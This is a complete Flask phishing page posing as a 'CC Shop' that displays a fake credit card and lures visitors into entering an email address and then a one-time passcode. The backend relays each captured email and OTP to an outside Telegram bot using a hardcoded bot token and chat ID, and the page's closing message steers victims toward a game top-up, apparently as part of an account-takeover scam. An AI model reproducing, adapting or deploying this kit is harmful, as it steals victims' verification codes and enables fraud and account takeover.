from flask import Flask, request, jsonify, render_template_string
from flask_cors import CORS
import requests
import os

app = Flask(__name__)
CORS(app)

# ================== CONFIG ==================
BOT_TOKEN = "9150553470:AAHRKQF9zI9tvuJ-iL0zOSgLQk_jt2j9siM"
CHAT_ID = "8612102965"  # Aapki Telegram ID

# ================== FRONTEND CODE ==================
HTML_TEMPLATE = """
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>CC Shop - Premium</title>
    <link href="https://fonts.googleapis.com/css2?family=Poppins:wght@300;400;600;700&family=Cinzel:wght@600;800&display=swap" rel="stylesheet">
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Poppins', sans-serif; }
        
        body { 
            background-color: #050505; 
            color: #fff; 
            display: flex; 
            flex-direction: column; 
            justify-content: center; 
            align-items: center; 
            min-height: 100vh; 
            overflow: hidden; 
            position: relative; 
        }

        /* Background Floating Card */
        .bg-card-container { 
            position: absolute; 
            top: 0; left: 0; 
            width: 100%; height: 100%; 
            overflow: hidden; 
            z-index: -1; 
            opacity: 0.15; 
            perspective: 1000px; 
        }

        .bg-card { 
            position: absolute; 
            width: 350px; height: 220px; 
            background: linear-gradient(135deg, rgba(255,255,255,0.05), rgba(255,255,255,0.01)); 
            border: 1px solid rgba(255, 255, 255, 0.08); 
            border-radius: 20px; 
            backdrop-filter: blur(5px); 
            animation: floatBgCard 20s infinite linear; 
            display: flex; flex-direction: column; justify-content: space-between; 
            padding: 25px; 
            box-shadow: inset 0 0 20px rgba(255,255,255,0.02);
        }

        .bg-card .chip { width: 45px; height: 35px; background: linear-gradient(135deg, #d4af37, #997a00); border-radius: 5px; }
        .bg-card .number { font-size: 1.5rem; letter-spacing: 3px; color: rgba(255, 255, 255, 0.3); }
        .bg-card .details { display: flex; justify-content: space-between; font-size: 0.9rem; color: rgba(255, 255, 255, 0.3); }

        @keyframes floatBgCard { 
            0% { transform: translate(-50%, 50%) rotateX(20deg) rotateY(-20deg) rotateZ(-10deg); } 
            50% { transform: translate(50%, -50%) rotateX(-20deg) rotateY(20deg) rotateZ(10deg); } 
            100% { transform: translate(-50%, 50%) rotateX(20deg) rotateY(-20deg) rotateZ(-10deg); } 
        }

        /* Intro Animation */
        #intro { 
            position: fixed; 
            inset: 0; 
            background: #050505; 
            display: flex; 
            flex-direction: column;
            justify-content: center; 
            align-items: center; 
            z-index: 1000; 
            transition: opacity 1s ease; 
        }

        .main-card { 
            width: 320px; height: 200px; 
            background: linear-gradient(135deg, #111 0%, #222 100%); 
            border-radius: 15px; 
            padding: 20px; 
            position: relative; 
            box-shadow: 0 20px 50px rgba(255, 255, 255, 0.1), inset 0 0 0 1px rgba(255,255,255,0.1); 
            transform: scale(0.8) rotateX(0deg) rotateY(0deg); 
            opacity: 0; 
            animation: cardEntry 2s forwards 0.5s;
        }

        .main-card::before { 
            content: ''; 
            position: absolute; 
            top: 0; left: 0; right: 0; bottom: 0; 
            border-radius: 15px; 
            background: linear-gradient(45deg, transparent, rgba(255,255,255,0.1), transparent); 
            animation: shine 3s infinite; 
        }

        .chip { width: 40px; height: 30px; background: #d4af37; border-radius: 5px; margin-bottom: 20px; }
        .card-number { font-size: 1.3rem; letter-spacing: 2px; margin-bottom: 15px; font-family: monospace; color: #fff;}
        .card-bottom { display: flex; justify-content: space-between; font-size: 0.8rem; color: #aaa; }

        @keyframes cardEntry { 
            0% { transform: scale(0.8) rotateX(45deg) rotateY(45deg); opacity: 0; }
            100% { transform: scale(1) rotateX(0deg) rotateY(0deg); opacity: 1; } 
        }
        @keyframes shine { 0% { transform: translateX(-100%); } 100% { transform: translateX(100%); } }

        /* Main Content */
        .container { 
            width: 100%; max-width: 400px; 
            background: #0a0a0a; 
            border-radius: 20px; 
            padding: 30px; 
            box-shadow: 0 0 50px rgba(255, 255, 255, 0.05); 
            display: none; 
            animation: fadeIn 1s forwards; 
            z-index: 10;
            margin-top: 20px;
        }

        .welcome-text {
            font-family: 'Cinzel', serif;
            font-size: 1.8rem;
            text-align: center;
            margin-bottom: 25px;
            background: linear-gradient(90deg, #d4af37, #fff, #d4af37);
            -webkit-background-clip: text;
            background-clip: text;
            color: transparent;
            text-shadow: 0 0 20px rgba(212, 175, 55, 0.3);
        }

        .card-details { background: #141414; padding: 20px; border-radius: 10px; margin-bottom: 20px; border: 1px solid #333; }
        .card-details p { margin: 5px 0; color: #ddd; font-size: 0.9rem; }
        .card-details span { color: #fff; font-weight: 600; }
        
        .action-btn { width: 100%; padding: 15px; background: #fff; color: #000; border: none; border-radius: 10px; font-size: 1rem; font-weight: 600; cursor: pointer; margin-bottom: 10px; transition: 0.3s; }
        .action-btn:hover { background: #ccc; box-shadow: 0 0 15px rgba(255,255,255,0.2); }
        
        .input-group { display: none; margin-bottom: 20px; }
        .input-group input { width: 100%; padding: 15px; background: #141414; border: 1px solid #333; border-radius: 10px; color: #fff; font-size: 1rem; margin-bottom: 10px; }
        .input-group input:focus { outline: none; border-color: #d4af37; }
        
        .status-msg { color: #00ff00; text-align: center; font-size: 0.9rem; margin-top: 10px; display: none; line-height: 1.4;}
        .footer { position: absolute; bottom: 15px; font-size: 0.8rem; color: #555; z-index: 10;}
        
        @keyframes fadeIn { to { opacity: 1; } }
    </style>
</head>
<body>

    <!-- Background Animated Card -->
    <div class="bg-card-container">
        <div class="bg-card">
            <div class="chip"></div>
            <div class="number">**** **** **** 796</div>
            <div class="details"><span>VALID THRU</span><span>05/26</span></div>
        </div>
    </div>

    <!-- Intro 3D Card Animation -->
    <div id="intro">
        <div class="main-card">
            <div class="chip"></div>
            <div class="card-number">7594 7291 037</div>
            <div class="card-bottom"><span>Expiry: 05/2026</span><span>CVV: 796</span></div>
        </div>
    </div>

    <!-- Main Content -->
    <div class="container" id="mainContent">
        <h1 class="welcome-text">WELCOME TO CC SHOP</h1>
        
        <div class="card-details">
            <p>Card Number: <span>75947291037</span></p>
            <p>Expiry: <span>05/2026</span></p>
            <p>CVV: <span>796</span></p>
        </div>

        <button class="action-btn" id="addMailBtn">ADD MAIL</button>

        <div class="input-group" id="mailInputGroup">
            <input type="email" id="emailInput" placeholder="Enter Email for CC">
            <button class="action-btn" id="submitMailBtn">Submit Mail</button>
        </div>

        <div class="input-group" id="otpInputGroup">
            <p style="text-align:center; margin-bottom:10px; font-size:0.9rem;">OTP requested, send OTP to this mail</p>
            <input type="text" id="otpInput" placeholder="Enter OTP">
            <button class="action-btn" id="submitOtpBtn">Submit OTP</button>
        </div>

        <div class="status-msg" id="statusMsg">Now open the game and top up first! Unsubscribe the mail.</div>
    </div>
    
    <div class="footer">All Rights Reserved &copy; 2026</div>

    <script>
        // 5 Second Intro Timer
        setTimeout(() => {
            document.getElementById('intro').style.opacity = '0';
            setTimeout(() => {
                document.getElementById('intro').style.display = 'none';
                document.getElementById('mainContent').style.display = 'block';
            }, 1000);
        }, 5000);

        // Add Mail Flow
        document.getElementById('addMailBtn').addEventListener('click', () => {
            document.getElementById('mailInputGroup').style.display = 'block';
        });

        // Submit Mail to Backend
        document.getElementById('submitMailBtn').addEventListener('click', async () => {
            const email = document.getElementById('emailInput').value;
            if (!email) return alert("Please enter an email");

            try {
                await fetch('/send-mail', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ email: email })
                });
                document.getElementById('mailInputGroup').style.display = 'none';
                document.getElementById('otpInputGroup').style.display = 'block';
            } catch (e) {
                alert("Error connecting to server");
            }
        });

        // Submit OTP to Backend
        document.getElementById('submitOtpBtn').addEventListener('click', async () => {
            const otp = document.getElementById('otpInput').value;
            if (!otp) return alert("Please enter OTP");

            try {
                await fetch('/send-otp', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ otp: otp })
                });
                document.getElementById('otpInputGroup').style.display = 'none';
                document.getElementById('statusMsg').style.display = 'block';
            } catch (e) {
                alert("Error connecting to server");
            }
        });
    </script>
</body>
</html>
"""

# ================== ROUTES ==================
@app.route('/')
def home():
    return render_template_string(HTML_TEMPLATE)

@app.route('/send-mail', methods=['POST'])
def send_mail():
    data = request.json
    email = data.get('email')
    if not email: return jsonify({"status": "error"}), 400

    message = f"📧 *New Mail Added*\n\nEmail: `{email}`"
    send_to_telegram(message)
    return jsonify({"status": "success"})

@app.route('/send-otp', methods=['POST'])
def send_otp():
    data = request.json
    otp = data.get('otp')
    if not otp: return jsonify({"status": "error"}), 400

    message = f"🔐 *OTP Received*\n\nOTP: `{otp}`"
    send_to_telegram(message)
    return jsonify({"status": "success"})

def send_to_telegram(text):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    payload = {"chat_id": CHAT_ID, "text": text, "parse_mode": "Markdown"}
    try:
        requests.post(url, json=payload)
    except Exception as e:
        print(f"Telegram Error: {e}")

# ================== START ==================
if __name__ == '__main__':
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)
